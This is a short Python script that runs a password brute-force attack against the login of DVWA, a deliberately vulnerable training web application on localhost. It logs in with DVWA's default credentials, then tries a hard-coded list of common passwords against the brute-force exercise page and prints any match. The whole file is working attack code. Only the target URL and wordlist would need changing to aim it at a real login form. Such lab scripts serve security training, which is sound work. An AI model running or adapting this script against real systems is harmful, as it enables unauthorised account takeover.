#!/usr/bin/env python3
"""Brute Force attack against DVWA."""
import requests, re

URL = "http://127.0.0.1:8080"
PASSWORDS = ["123456", "password", "admin", "qwerty", "letmein",
             "welcome", "monkey", "dragon", "master", "abc123",
             "12345678", "football", "iloveyou", "shadow", "sunshine"]

session = requests.Session()

# Login
r = session.get(f"{URL}/login.php")
token = re.search(r"name='user_token' value='([a-f0-9]+)'", r.text)
session.post(f"{URL}/login.php", data={
    "username": "admin", "password": "password",
    "Login": "Login", "user_token": token.group(1) if token else ""
})
print("[+] Logged in")

# Brute force
for i, pwd in enumerate(PASSWORDS, 1):
    r = session.get(f"{URL}/vulnerabilities/brute/",
                   params={"username": "admin", "password": pwd, "Login": "Login"})
    if "incorrect" not in r.text.lower():
        print(f"[+] FOUND: admin:{pwd} (attempt {i})")
        break
    print(f"[-] {i}. {pwd} — failed")
else:
    print("[-] Password not found in wordlist")
